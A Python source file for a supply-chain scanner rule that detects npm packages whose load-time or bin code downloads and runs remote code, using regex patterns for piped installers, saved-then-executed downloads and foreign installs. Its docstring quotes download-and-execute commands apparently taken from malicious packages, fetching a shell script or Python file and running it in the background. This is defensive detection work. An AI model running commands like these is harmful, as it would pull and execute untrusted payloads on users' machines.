"""Code the package runs downloads something and runs it (Stage 3, step 4 W20b).

`npm.install-download` reads install code. A package whose payload runs when it is loaded, or
when its command is typed, downloads in its runtime code instead: `internallib_v157` runs
`curl <ip>:8000/shell.sh > /tmp/shell`, `chmod +x /tmp/shell` and `/tmp/shell &` from a
function its entry exports; `mgc`'s `bin` script builds `curl -o /tmp/ld.py -s <url> &&
nohup bash -c "python3 /tmp/ld.py"` and hands it to `execSync`. `code.download-exec` reads the
commands that code hands to a runner (`lang.at_load.run_commands`: `exec`, `execSync`,
`spawn`, `execa`, ... or a function of the file wrapping one, with every text a variable
command is given) in the files loading the package runs (`CodeChange.load`) and in the files
its `bin` names, and fires on these forms:

- **`pipe`**: a download piped into an interpreter or a shell (`curl ... | sh`, `wget -qO-
  ... | python3`, `iwr ... | iex`), or run from a command substitution (`bash -c "$(curl
  ...)"`, `iex (iwr ...)`, `DownloadString(...) | iex`);
- **`fetch-run`**: a download saved to a file (`curl -o P`, `curl -fsSLo P`, `curl -o/P`,
  `curl ... > P`, `wget -qO P`, `-OutFile P`, `DownloadFile(url, P)`) that a command of the
  same file then makes executable or runs (`chmod +x P`, `P`, `sh P`, `python3 P`, `node P`,
  `cscript P`, `nohup ... P`);
- **`npm`**: `npm install` of packages that are not the package's dependencies
  (`install_download._foreign_package`), the same test as `npm.install-download`'s `npm` form;
  for a command only in a `bin` file, only a global install or a spec from outside the
  registry (`REMOTE_SPEC`, v2): a scaffolder's `npm install -D <tooling>` is not a download.

A download on its own is not a form: runtime code that asks `curl` for an API response, or
fetches a page, is ordinary. Only new or changed commands count: on an update, a command
whose text the previous version's code already ran gives nothing. MEDIUM, weight 3.
"""

from __future__ import annotations

import re
from collections.abc import Iterator, Mapping, Sequence
from typing import Any, Final

from kitsunox.core.models import Evidence, EvidenceKind, Finding, Severity
from kitsunox.core.rules import BaseRule
from kitsunox.ecosystems.npm.rules.install_download import (
    NPM_INSTALL,
    NPM_INSTALL_ARGV,
    _foreign_package,
    _npm_names,
)
from kitsunox.ecosystems.npm.rules.load_time import bin_files
from kitsunox.stages.ast import CodeChange, PathRunCommand

_FETCH_WORD: Final = (
    r"(?:curl|wget|iwr|irm|Invoke-WebRequest|Invoke-RestMethod|Start-BitsTransfer)(?:\.exe)?"
)
# Where a command word starts: the start of the text, after a separator, a quote or `$(`.
_AT: Final = r"(?:^|(?<=[\s;&|(\"'`]))"
FETCH: Final = re.compile(_AT + _FETCH_WORD + r"(?![\w.-])", re.IGNORECASE)
# `| env bash`, `| /usr/bin/env -i sh` (v2, fix loop F4, R8-11).
_ENV: Final = r"(?:(?:(?:/usr)?(?:/local)?/bin/)?env\s+(?:-\S+\s+)*(?:\w+=\S*\s+)*)?"
_INTERPRETER: Final = (
    r"(?:sudo\s+(?:-\S+\s+)*)?" + _ENV + r"(?:(?:/usr)?(?:/local)?/bin/)?"
    r"(?:sh|bash|zsh|dash|ksh|python[\d.]*|node|perl|ruby|php|iex|Invoke-Expression"
    r"|powershell|pwsh)(?:\.exe)?(?![\w.-])"
)
PIPE: Final = re.compile(
    _AT + _FETCH_WORD + r"(?![\w.-])[^|\n]*\|\s*" + _INTERPRETER, re.IGNORECASE
)
SUBSHELL: Final = re.compile(
    r"(?:sh|bash|zsh|python[\d.]*|node|eval)\s+(?:-\w+\s+)*[\"']?(?:\$\(|`)\s*(?:curl|wget)\b"
    r"|\b(?:iex|Invoke-Expression)\b[^\n]{0,60}?"
    r"(?:\biwr\b|\birm\b|Invoke-WebRequest|Invoke-RestMethod|DownloadString|Net\.WebClient)"
    r"|DownloadString\s*\([^)]*\)\s*\|\s*(?:iex|Invoke-Expression)\b",
    re.IGNORECASE,
)
_PATH: Final = r"[\"']?([^\s\"'&;|<>()`]+)"
# Where a download command saves what it fetched (group 1). v2 (fix loop F4, R8-11): also a
# cluster of short flags ending in the output flag (`-fsSLo P`, `wget -qO P`), the value
# attached to `-o` when it is a path (`-o/tmp/x`), and `>` with no space before it.
OUTPUT: Final = re.compile(
    r"(?:\s(?:--output|--output-document|-OutFile|-Destination)(?:\s+|=)"
    r"|\s-[a-z]*o(?:\s+|=)"
    r"|\s-o(?=[/.~$%]|[a-z]:[\\/])"
    r"|(?<![\d&>])>>?\s*)" + _PATH,
    re.IGNORECASE,
)
DOWNLOAD_FILE: Final = re.compile(
    r"DownloadFile(?:Async)?\s*\(\s*[^,]{1,300},\s*" + _PATH, re.IGNORECASE
)
# What separates one command from the next in a command line.
_SEGMENT: Final = re.compile(r"&&|\|\||[;&|\n(]|\$\(|\bthen\b|\bdo\b")
# A command that makes a file executable or runs it: its first words.
RUNNER_WORDS: Final = re.compile(
    r"(?:sudo\s+)?(?:nohup\s+|exec\s+|start\s+(?:/\w+\s+)*|setsid\s+)*"
    r"(?:chmod|sh|bash|zsh|dash|python[\d.]*|node|perl|ruby|php|cscript|wscript|source|\."
    r"|powershell(?:\.exe)?|pwsh|osascript)(?![\w.-])",
    re.IGNORECASE,
)
# A `chmod` that makes a file executable (`+x`, `u+x`, `755`, `0700`), not `chmod a+r` (a
# keyring made readable: `ppreview`'s DDEV setup on the live dev slices).
EXECUTABLE_MODE: Final = re.compile(r"(?<![\w-])(?:[ugoa]*\+[rwX]*x|0?[1357][0-7]{2})(?![\w])")
_NOT_A_FILE: Final = frozenset({"-", "/dev/null", "nul", "$null"})
MAX_SHOWN: Final = 3
SNIPPET_CHARS: Final = 200

FORM_TEXT: Final = {
    "pipe": "pipes a download into a shell or an interpreter",
    "fetch-run": "saves a download to a file and then makes it executable or runs it",
    "npm": "installs packages that are not its dependencies",
}


def _segments(text: str) -> list[tuple[int, int]]:
    """The (start, end) of each command of a command line (`_SEGMENT`)."""
    out, start = [], 0
    for match in _SEGMENT.finditer(text):
        out.append((start, match.start()))
        start = match.end()
    out.append((start, len(text)))
    return out


def outputs(text: str) -> list[tuple[str, int]]:
    """(path, offset of its command) for each file a download command of `text` saves to."""
    found = []
    for start, end in _segments(text):
        segment = text[start:end]
        if FETCH.search(segment):
            found += [(m.group(1), start) for m in OUTPUT.finditer(segment)]
    found += [(m.group(1), -1) for m in DOWNLOAD_FILE.finditer(text)]  # spans `(`: no command
    return [(p, at) for p, at in found if p.lower() not in _NOT_A_FILE and len(p) > 1]


def runs_file(text: str, path: str, skip: int | None = None) -> bool:
    """Whether a command of `text` (not the one starting at `skip`) makes `path` executable
    or runs it: `path` is the command's program, or the command starts with `RUNNER_WORDS`."""
    token = re.compile(r"(?:^|(?<=[\s\"'=]))" + re.escape(path) + r"(?=$|[\s\"';&|)])")
    for start, end in _segments(text):
        if start == skip:
            continue
        segment = text[start:end]
        found = token.search(segment)
        if found is None:
            continue
        head = segment.lstrip(" \t\"'")
        if head.startswith(path):
            return True
        runner = RUNNER_WORDS.match(head)
        if runner is not None and (
            not runner.group().lower().rstrip().endswith("chmod") or EXECUTABLE_MODE.search(segment)
        ):
            return True
    return False


# A spec `npm install` fetches from outside the registry: a URL, a git or hosted-git spec, a
# remote tarball, GitHub's `owner/repo` shorthand (v2, fix loop F4, R8-24).
# v3 (review round 1 of the fix loop): also a `file:` spec and a tarball's path
# (`npm install file:/tmp/x.tgz`, `./x.tar.gz`), which a CLI fetched first.
REMOTE_SPEC: Final = re.compile(
    r"^(?:https?:|git(?:\+[a-z]+)?:|(?:github|gitlab|bitbucket|gist):|file:"
    r"|[a-z0-9][\w.-]*/[\w.-]+(?:#\S*)?$|\S+\.(?:tgz|tar\.gz)$)",
    re.IGNORECASE,
)
# An install outside the user's project (v3 adds `--global=true`, a cluster of short flags
# with `g` (`-gf`) and `--prefix`/`-C` with an absolute or home path; v4, review round 2 of
# the fix loop: the same configured through npm's environment, `npm_config_global=true`,
# `NPM_CONFIG_PREFIX=/abs`, `npm_config_location=global`, and a prefix from any substitution,
# `--prefix ${os.homedir()}/.kx`, `$HOME`). v5 (review round 3): a substitution only when it
# names a home or system place (`$HOME`, `${os.homedir()}`, `${process.env.APPDATA}`,
# `$(npm root -g)`); `--prefix ${targetDir}` or `$PWD` is the user's project, where a
# scaffolder installs its tooling.
_HOME_PLACE: Final = (
    r"\$(?:HOME\b|\{\s*(?:HOME|USERPROFILE|APPDATA|LOCALAPPDATA|XDG_\w+)\s*\}"
    r"|\{\s*(?:os\s*\.\s*)?homedir\s*\(\s*\)\s*\}"
    r"|\{\s*process\s*\.\s*env\s*\.\s*(?:HOME|USERPROFILE|APPDATA|LOCALAPPDATA|PROGRAMDATA"
    r"|XDG_\w+|npm_config_prefix|NPM_CONFIG_PREFIX)\s*\}"
    r"|\(\s*npm\s+(?:root|prefix|config\s+get\s+prefix)\s+-g\s*\)"
    r"|\{\s*(?:homedir|home|HOME_DIR|homeDir)\s*\})"
)
GLOBAL_FLAG: Final = re.compile(
    r"(?:^|\s)(?:(?:-[a-zA-Z]*g[a-zA-Z]*|--global(?:=(?!false\b|0\b)\S*)?|--location[= ]global)"
    r"(?=\s|$)|(?:--prefix|-C)(?:=|\s+)[\"']?(?:/|~|" + _HOME_PLACE + r"|%\w+%|[A-Za-z]:[\\/])"
    r"|(?i:npm_config_(?:global=(?![\"']?(?:false|0)\b)\S|prefix=\S|location=[\"']?global\b)))"
)


def forms(
    text: str,
    others: Sequence[str],
    manifest: Mapping[str, Any],
    name: str,
    *,
    bin_command: bool = False,
) -> list[str]:
    """The forms of one command `text` (module docstring); `others`: the other commands of
    its file, where a saved download may be run. `bin_command`: `text` is only in a file the
    package's `bin` names (v2, R8-24): its `npm` form needs a global install or a spec from
    outside the registry, since a CLI that installs tooling into the user's project
    (`npm install -D tailwindcss`) is a scaffolder, not a download it runs."""
    found = []
    if PIPE.search(text) or SUBSHELL.search(text):
        found.append("pipe")
    for path, start in outputs(text):
        if runs_file(text, path, skip=start) or any(runs_file(o, path) for o in others):
            found.append("fetch-run")
            break
    for match in (*NPM_INSTALL.finditer(text), *NPM_INSTALL_ARGV.finditer(text)):
        names = [n for n in _npm_names(match.group(1)) if _foreign_package(n, manifest, name)]
        if bin_command and not GLOBAL_FLAG.search(
            match.group(0).replace('"', " ").replace("'", " ")
        ):
            names = [n for n in names if REMOTE_SPEC.match(n)]
        if names:
            found.append("npm")
            break
    return found


def _scope(change: CodeChange) -> Iterator[tuple[PathRunCommand, bool]]:
    """The commands of the files loading the package runs and of the files its `bin` names,
    each with whether it is only in a `bin` file (not loaded)."""
    seen = set()
    for item in change.load.run_commands if change.load is not None else ():
        seen.add((item.path, item.command.line, item.command.text))
        yield item, False
    bins = bin_files(change.snapshot.manifest)
    for item in change.after.run_commands:
        if item.path in bins and (item.path, item.command.line, item.command.text) not in seen:
            yield item, True


def _where(item: PathRunCommand, bin_only: bool) -> str:
    """Where the evidence's command runs: in a `bin` command (v2: it said "at load" when the
    call ran at the `bin` file's top level), or at load."""
    if bin_only:
        return ", bin"
    return ", at load" if item.command.at_load else ""


def _normal(text: str) -> str:
    return " ".join(text.split())


class DownloadExec(BaseRule):
    """Runtime code (what loading the package or its `bin` commands run) downloads something
    and runs it, or installs packages it doesn't depend on (module docstring). Only commands
    the previous version's code didn't run count.

    v2 (fix loop F4, 2026-12-24): an output flag in a cluster of short flags or with its path
    attached and `>` with no space (`OUTPUT`), `| env bash` and a backtick substitution
    (R8-11); a `bin` command's `npm` form needs `-g` or a spec from outside the registry
    (R8-24), and its evidence says `bin`, not `at load`; with extractor v24 a variable's
    values are those of its own scope (K-6) and `npm.install-download`'s command start reads
    environment assignments (K-1).

    v3 (review round 1 of the fix loop, extractor v27): a wrapper handed its command through
    a callback (`setTimeout(run, 0, c)`, `[c].forEach(run)`, `run.call(null, c)`) or an
    inline callback's parameter keeps the file's values of its name, and a parameter's
    default value is one of its values (`lang.at_load._Scopes`); a `bin` command's global
    install also by `--global=true`, `-gf` or `--prefix /abs`, and a `file:` or tarball
    spec counts as from outside the registry.

    v4 (review round 2 of the fix loop, extractor v28): a wrapper stored in an object or on a
    member (`{ run }`, `exports.run = run`, `o.go = (c) => ...`, a class field, a prototype
    method) is followed through the method calls of that property, so its parameter gets
    their arguments; a member of another object named like the wrapper (`argv.run`) no longer
    hands it on; a `bin` command's global install also through npm's environment
    (`npm_config_global=true`, `NPM_CONFIG_PREFIX=/abs`) or a substituted prefix.

    v5 (review round 3 of the fix loop, extractor v29): a substituted prefix is global only
    when it names a home or system place (`$HOME`, `${os.homedir()}`, `$(npm root -g)`):
    `npm install --prefix ${targetDir} tailwindcss` installs into the user's project; a
    member read of a method's name on another object (`if (argv.run)`, `stats.run += 1`)
    no longer hands on a member-assigned function, a class field or method, or an object's
    method (`lang.at_load._Scopes`)."""

    id = "code.download-exec"
    version = 5
    severity = Severity.MEDIUM
    weight = 3.0
    title = "Runtime code downloads something and runs it"

    def evaluate_code(self, change: CodeChange) -> Sequence[Finding]:
        before = (
            {_normal(c.command.text) for c in change.before.run_commands}
            if change.before is not None
            else set()
        )
        manifest, name = change.snapshot.manifest, change.snapshot.ref.name
        by_path: dict[str, list[str]] = {}
        for item in change.after.run_commands:
            by_path.setdefault(item.path, []).append(item.command.text)
        found: list[tuple[str, PathRunCommand, bool]] = []
        for item, bin_only in _scope(change):
            text = item.command.text
            if _normal(text) in before:
                continue
            others = [o for o in by_path.get(item.path, []) if o != text]
            found += [
                (form, item, bin_only)
                for form in forms(text, others, manifest, name, bin_command=bin_only)
            ]
        if not found:
            return ()
        names = sorted({form for form, _, _ in found}, key=list(FORM_TEXT).index)
        shown: dict[str, tuple[str, PathRunCommand, bool]] = {}
        for form, item, bin_only in found:
            shown.setdefault(form, (form, item, bin_only))
        return (
            self.finding(
                "Code this version runs when it is loaded or when its command is typed "
                + "; ".join(FORM_TEXT[form] for form in names)
                + ". What it downloads is not in the tarball, so no static rule reads it.",
                *(
                    Evidence(
                        kind=EvidenceKind.FILE_SPAN,
                        path=item.path,
                        line_start=item.command.line,
                        line_end=item.command.line,
                        snippet=f"[{form}{_where(item, bin_only)}] "
                        + _normal(item.command.text)[:SNIPPET_CHARS],
                    )
                    for form, item, bin_only in list(shown.values())[:MAX_SHOWN]
                ),
            ),
        )


RULES: Final = (DownloadExec(),)
